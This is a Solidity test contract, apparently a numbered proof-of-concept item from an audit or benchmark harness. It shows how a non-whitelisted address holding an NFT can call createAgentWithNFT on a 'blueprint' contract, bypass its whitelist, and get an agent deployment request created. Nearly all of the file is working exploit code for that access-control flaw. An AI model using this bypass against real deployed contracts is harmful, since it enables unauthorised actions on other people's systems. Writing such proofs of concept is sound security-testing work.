// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "./MockERC721.sol";

contract Exploit_576_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Normal admin setup: set the NFT contract address
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // Non-whitelisted attacker owns an NFT
        address attacker = address(0xBEEF);
        _attacker(attacker);
        nft.mint(attacker, 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        // Attacker bypasses whitelist by calling createAgentWithNFT
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: agent created for non-whitelisted attacker
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent not created"
        );
    }
}
